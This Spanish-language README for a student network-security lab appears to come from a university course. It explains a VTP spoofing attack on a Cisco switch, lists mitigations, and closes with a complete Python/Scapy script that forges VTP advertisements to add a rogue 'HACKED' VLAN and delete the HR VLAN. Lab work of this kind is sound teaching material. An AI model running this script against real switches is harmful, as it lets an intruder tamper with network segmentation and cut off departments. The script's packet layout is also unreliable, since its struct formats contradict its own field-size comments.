# SegR_VTP-Attack-Simulaci-n-con-Scapy
Script en Python con Scapy que simula un ataque VTP Attack, realizado como asignación de Seguridad de Redes con el profesor Jonathan Rondón :))


# VTP Attack - Manipulación de VLANs mediante VTP Spoofing
Autor: Dayreni Elizabeth Feliz Castillo
Asignatura: Seguridad de Redes  
Profesor: Jonathan Rondón  
Institución: Instituto Tecnológico de Las Américas (ITLA)  

----

### Descripción

Este laboratorio demuestra un ataque contra el protocolo VTP (VLAN Trunking Protocol), en el cual un atacante envía mensajes VTP falsificados con un número de revisión mayor para modificar la base de datos VLAN del switch.

El ataque permite:

- Agregar VLANs maliciosas
- Eliminar VLANs legítimas
- Interrumpir la comunicación de red
- Comprometer la segmentación de red

Este ataque explota la falta de autenticación en VTP versión 2.

---

# Objetivo del Script

El script tiene como objetivo:

- Suplantar un servidor VTP legítimo
- Enviar mensajes VTP Summary Advertisement falsificados
- Enviar mensajes VTP Subset Advertisement manipulados
- Incrementar el número de revisión VTP
- Modificar la base de datos VLAN del switch

Específicamente:

Ataque 1:
- Agrega VLAN 99 llamada "HACKED"

Ataque 2:
- Elimina VLAN 20 (RRHH)

---

# Topología de Red

La topología se compone de un switch Cisco (SW1) configurado como servidor VTP y un atacante conectado a un puerto configurado como dynamic desirable


---
#### Dispositivos y Roles
- **SW1 (Switch Cisco)**: Servidor VTP en el dominio Itla.
- **Atacante (Kali Linux)**: Conectado a la interfaz Ethernet0/1 del switch. Su interfaz de red es eth1.
- **PC1:** Host en la VLAN 10 (VENTAS).
- **PC2**: Host en la VLAN 20 (RRHH).

---

## Interfaces

| Interfaz | Descripción | Modo | VLAN |
|--------|-------------|------|------|
| Ethernet0/0 | Conexión a Router | Trunk | Todas |
| Ethernet0/1 | Conexión atacante | Dynamic Desirable | Negocia trunk |
| Ethernet0/2 | PC1 | Access | VLAN 10 |
| Ethernet0/3 | PC2 | Access | VLAN 20 |

---

##Configuración de VLANs en SW1

| ID VLAN | Nombre    | Propósito            | Interfaz Asociada | Red               |
|---------|-----------|----------------------|-------------------|-------------------|
| 1       | default   | Nativa/Management    | Vlan1             | N/A               |
| 10      | VENTAS    | Departamento de Ventas| Ethernet0/2       | 192.168.10.0/24   |
| 20      | RRHH      | Recursos Humanos     | Ethernet0/3       | 192.168.20.0/24   |

---

##Funcionamiento del Ataque

El script realiza las siguientes acciones:

1. Construye paquete VTP Summary Advertisement falsificado
2. Asigna número de revisión mayor (100)
3. Envía paquete al switch
4. Envía Subset Advertisement con VLAN maliciosa
5. El switch acepta la nueva configuración

Luego:

6. Incrementa revisión a 101
7. Envía nueva configuración eliminando VLAN 20

El switch actualiza su base de datos VLAN.

---

# Parámetros utilizados

| Parámetro | Valor |
|---------|------|
| Interfaz atacante | eth1 |
| Dominio VTP | Itla |
| Versión VTP | 2 |
| VLAN agregada | 99 |
| VLAN eliminada | 20 |
| Revision inicial | 100 |
| Revision final | 101 |
| MAC destino | 01:00:0C:CC:CC:CC |

---

##Requisitos para Utilizar la Herramienta
1. **Sistema Operativo:** Kali Linux (o cualquier distribución Linux con Python 3 y Scapy).
2. **Privilegios**: Se deben ejecutar con sudo o como usuario root para poder crear y enviar paquetes de capa 2.
3. **Dependencias de Python**
```bash
pip install scapy
```
4. **Conectividad Física**: El atacante debe estar conectado a un puerto del switch configurado en modo  `dynamic desirable` , `auto` o `on` para que se negocie un trunk.

5. **Librería `struct`**: Incluida en la biblioteca estándar de Python.

##Medidas de Mitigación
1. **Desactivar VTP si no es necesario**: La medida más segura es no usar VTP y configurar las VLANs de forma estática en cada switch.

2. **Usar VTP versión 3**: VTPv3 incluye una mejora de seguridad al permitir configurar un dominio oculto y una contraseña, evitando la suplantación.

3. **Configurar Contraseña VTP**: En VTPv2, se puede configurar una contraseña MD5 para autenticar los mensajes. Aunque no es infalible, añade una capa de protección. 
```
vtp password [contraseña segura] 
```
4. **Asegurar Puertos de Acceso:** Configurar los puertos de usuario como  `switchport mode access ` y habilitar  `BPDU Guard ` para evitar que se conviertan en trunks.

5. **Limitar Puertos Trunk:** No dejar puertos en modo dynamic desirable o auto. Configurar los trunks de forma explícita (switchport mode trunk).

## Conclusión :) 

El protocolo VTP es vulnerable a ataques de spoofing cuando no se implementan mecanismos de seguridad adecuados.

Un atacante puede modificar completamente la configuración VLAN enviando paquetes falsificados con números de revisión superiores.


## Script :p

```
#!/usr/bin/env python3

from scapy.all import *
import time
import socket

conf.checkIPaddr = False

# Configuración de la interfaz
attacker_intf = "eth1"
src_mac = get_if_hwaddr(attacker_intf)
dst_mac = "01:00:0C:CC:CC:CC"

# Datos VTP
vtp_domain = "Itla"
vtp_version = 2
updater_ip_str = "1.1.1.1"

def get_vtp_timestamp():
    return int(time.time() - 725846400)

def build_vtp_summary(revision):
    domain_str = vtp_domain.ljust(32, '\x00')
    updater_id_bytes = socket.inet_aton(updater_ip_str)
    timestamp_val = get_vtp_timestamp()
 
    # Estructura Summary:
    # Version(1B) | Code(1B) | Followers(1B) | DomainLen(1B) | Domain(32B) | Rev(4B) | UpdaterID(4B) | Timestamp(4B) | MD5(16B)
 
    # El formato string tiene 8 elementos antes del MD5
    header = struct.pack(
        "!BBBI32sIII",  # B=Byte, I=Unsigned Int, 32s=String 32 bytes
        vtp_version,
        1,             # Code: Summary
        1,             # Followers
        len(vtp_domain),
        domain_str.encode(),
        revision,
        int.from_bytes(updater_id_bytes, 'big'),
        timestamp_val
    )
 
    md5_digest = b'\x00' * 16
 
    vtp_raw = Raw(header + md5_digest)

    pkt = Ether(src=src_mac, dst=dst_mac) / \
          Dot1Q(vlan=1, type=0x2000) / \
          Raw(b'\x00\x00\x0C\x20\x00') / \
          vtp_raw

    return pkt

def build_vtp_subset(vlan_list, revision):
    domain_str = vtp_domain.ljust(32, '\x00')
 
    vlan_bytes = b""
    for vlan in vlan_list:
        # Estructura VLANInfo:
        # Type(2B) | Len(2B) | ID(2B) | MaxID(2B) | Status(4B) | Name(32B)
        v_name = vlan['name'].encode().ljust(32, b'\x00')
        v_bytes = struct.pack(
            "!HHHHI32s",
            1,              # Type
            42,             # Len
            vlan['id'],
            vlan['id'],
            vlan['status'],
            v_name
        )
        vlan_bytes += v_bytes

    # Estructura Subset:
    # Version(1B) | Code(2B) | Followers(1B) | DomainLen(1B) | Domain(32B) | Rev(4B) | SeqNum(1B)
    subset_header = struct.pack(
        "!BBBI32sIB",
        vtp_version,
        2,              # Code: Subset
        0,              # Followers
        len(vtp_domain),
        domain_str.encode(),
        revision,
        1               # SeqNum
    )
 
    vtp_raw = Raw(subset_header + vlan_bytes)

    pkt = Ether(src=src_mac, dst=dst_mac) / \
          Dot1Q(vlan=1, type=0x2000) / \
          Raw(b'\x00\x00\x0C\x20\x00') / \
          vtp_raw

    return pkt

# --- ATAQUE COMPLETO ---

vlan_list_add = [
    {'id': 1, 'name': 'default', 'status': 1},
    {'id': 10, 'name': 'VENTAS', 'status': 1},
    {'id': 20, 'name': 'RRHH', 'status': 1},
    {'id': 99, 'name': 'HACKED', 'status': 1}
]

vlan_list_del = [
    {'id': 1, 'name': 'default', 'status': 1},
    {'id': 10, 'name': 'VENTAS', 'status': 1}
]

# Agregar VLAN 99
print("[*] Enviando Summary (Rev 100)...")
sendp(build_vtp_summary(revision=100), iface=attacker_intf, verbose=0)
time.sleep(0.1)
print("[*] Enviando Subset con VLANs (Incluye VLAN 99)...")
sendp(build_vtp_subset(vlan_list_add, revision=100), iface=attacker_intf, verbose=0)
print("[+] Ataque 1 completado.")

time.sleep(1)

# Eliminar VLAN 20
print("[*] Enviando Summary (Rev 101)...")
sendp(build_vtp_summary(revision=101), iface=attacker_intf, verbose=0)
time.sleep(0.1)
print("[*] Enviando Subset con VLANs (VLAN 20 omitida)...")
sendp(build_vtp_subset(vlan_list_del, revision=101), iface=attacker_intf, verbose=0)
print("[+] Ataque 2 completado.")

============
Verificaciones
============

tcpdump -i eth1 -nn -e -v 'vtp'
show vtp status
show vlan brief

```
